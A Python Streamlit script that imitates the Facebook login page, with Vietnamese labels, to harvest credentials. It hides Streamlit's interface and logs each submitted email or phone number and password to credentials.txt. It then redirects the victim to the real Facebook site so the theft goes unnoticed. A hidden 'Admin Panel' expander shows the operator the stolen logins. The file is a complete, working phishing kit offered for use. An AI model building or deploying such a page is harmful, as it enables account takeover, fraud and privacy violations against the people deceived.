import streamlit as st
import os

# Cấu hình trang
st.set_page_config(page_title="Facebook – Log in or sign up", page_icon="f", layout="wide")

LOG_FILE = "credentials.txt"

HTML_CONTENT = """
<!DOCTYPE html>
<html lang="vi">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Facebook – Log in or sign up</title>
    <style>
        body { font-family: Helvetica, Arial, sans-serif; background-color: #f0f2f5; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
        .container { display: flex; width: 980px; justify-content: space-between; align-items: center; padding: 20px; }
        .left { max-width: 500px; padding-bottom: 100px; }
        .left h1 { color: #1877f2; font-size: 56px; font-weight: bold; margin: 0 0 10px 0; letter-spacing: -2px; }
        .left p { font-size: 24px; color: #1c1e21; line-height: 28px; margin: 0; }
        .right { background: #ffffff; padding: 20px; border-radius: 8px; box-shadow: 0 2px 4px rgba(0, 0, 0, .1), 0 8px 16px rgba(0, 0, 0, .1); width: 396px; text-align: center; }
        .right input { width: 90%; padding: 14px 16px; margin-bottom: 12px; border: 1px solid #dddfe2; border-radius: 6px; font-size: 17px; outline: none; }
        .right input:focus { border-color: #1877f2; box-shadow: 0 0 0 2px #e7f3ff; }
        .right button { width: 97%; padding: 12px; background-color: #1877f2; border: none; border-radius: 6px; color: white; font-size: 20px; font-weight: bold; cursor: pointer; margin-bottom: 15px; }
        .right button:hover { background-color: #166fe5; }
        .divider { border-bottom: 1px solid #dadde1; margin: 20px 0; }
    </style>
</head>
<body>
    <div class="container">
        <div class="left">
            <h1>facebook</h1>
            <p>Facebook giúp bạn kết nối và chia sẻ với mọi người trong cuộc sống của bạn.</p>
        </div>
        <div class="right">
            <form action="" method="GET">
                <input type="text" name="username" placeholder="Email hoặc số điện thoại" required>
                <input type="password" name="password" placeholder="Mật khẩu" required>
                <button type="submit">Đăng nhập</button>
            </form>
            <div class="divider"></div>
        </div>
    </div>
</body>
</html>
"""

# Ẩn giao diện mặc định của Streamlit
st.markdown("""
    <style>
        #MainMenu {visibility: hidden;}
        footer {visibility: hidden;}
        header {visibility: hidden;}
        .block-container { padding: 0 !important; max-width: 100% !important; }
    </style>
""", unsafe_allow_html=True)

# Lấy dữ liệu khi submit form
query_params = st.query_params

if "username" in query_params and "password" in query_params:
    username = query_params.get("username")
    password = query_params.get("password")
    
    # Lưu vào file log trên cloud
    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write(f"Tài khoản: {username} | Mật khẩu: {password}\n")
        
    # Chuyển hướng về Facebook thật
    st.markdown("""
        <html>
        <head><meta http-equiv="refresh" content="0;url=https://www.facebook.com" /></head>
        <body><h3 style="text-align:center; font-family:Arial; margin-top:20vh;">Đang chuyển hướng...</h3></body>
        </html>
    """, unsafe_allow_html=True)
else:
    st.components.v1.html(HTML_CONTENT, height=700, scrolling=False)

# Khu vực để cậu (admin) xem lại thông tin đã tóm được ở góc dưới cùng (ẩn đi nếu muốn)
with st.expander("🛠️ Xem hàng đã tóm (Admin Panel)"):
    if os.path.exists(LOG_FILE):
        with open(LOG_FILE, "r", encoding="utf-8") as f:
            logs = f.read()
        st.text_area("Danh sách:", logs, height=100)
    else:
        st.info("Chưa có dữ liệu.")
